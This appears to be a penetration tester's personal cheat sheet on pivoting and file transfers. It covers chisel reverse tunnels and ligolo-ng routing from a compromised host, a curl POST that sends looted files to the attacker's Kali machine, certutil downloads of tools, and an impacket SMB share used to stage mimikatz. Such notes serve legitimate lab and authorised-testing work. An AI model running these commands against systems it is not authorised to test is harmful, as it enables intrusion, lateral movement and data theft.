# 06 · Pivoting & Transfers

Once a foothold host has a second NIC into a network my Kali can't reach, I tunnel through
it. And across every multi-host set, moving files cleanly in both directions is half the
battle — so both live here.

> Placeholders: `$TARGET` = pivot host, `$KALI` = my IP, `$INTERNAL` = an internal host.

## Pivoting

### Chisel (reverse tunnel)

Server on Kali, client on the target, reverse-forwarding an internal port back to me:

```bash
# Kali (server):
chisel server --reverse --port 51234
# Target (client):
.\chisel.exe client $KALI:51234 R:8081:127.0.0.1:8000
# syntax: R:<Kali_port>:<target_host>:<target_port>  → now hit 127.0.0.1:8081 on Kali
```

**Port-collision lesson (this bit me):** `Server cannot listen on R:8000=>8000` means the
Kali port is already taken — usually a lingering `uploadserver`/`http.server`. Check and
either kill it or remap to a free Kali port:

```bash
sudo ss -tulnp | grep 8000      # or: sudo lsof -i :8000
sudo kill -9 <PID>              # free it …
# … or just shift the Kali side:  R:8081:127.0.0.1:8000
```

The `Client version differs from server version` line is only a warning — the `cannot
listen` error is the one actually dropping the tunnel.

### Ligolo-ng (route into an internal subnet)

When the pivot host exposes a whole internal subnet (not just one port), I run a ligolo
agent on it and route the subnet through the tun interface — I deploy the agent under a
user whose session I can restart easily, so a dropped connection is a quick recovery, not a
re-exploit.

## File transfers

### Kali ← Windows (exfil)

```bash
# Kali: accept POST uploads (plain http.server can't)
pip install uploadserver && python3 -m uploadserver 8000
```
```powershell
# Windows: POST the file back
curl.exe -X POST http://$KALI:8000/upload -F "files=@C:\TEMP\winPEAS.txt"
Compress-Archive -Path "C:\loot" -DestinationPath loot.zip      # bundle first if needed
```

### Kali → Windows (ingress)

```powershell
certutil -urlcache -split -f http://$KALI/chisel.exe chisel.exe
```

### SMB share (impacket)

```bash
# Kali:
impacket-smbserver test . -smb2support -username test -password test
```
```bat
:: Windows:
net use m: \\$KALI\test /user:test test
copy mimikatz.exe m:\
```

### Over an existing session

```text
evil-winrm         → upload <local> C:\path   /   download <remote> /home/boaz
impacket psexec    → lput <file>  /  lget <file>     (lands in C:\Windows)
xfreerdp /drive    → copy via  \\tsclient\<share>\
```

*— boaz*
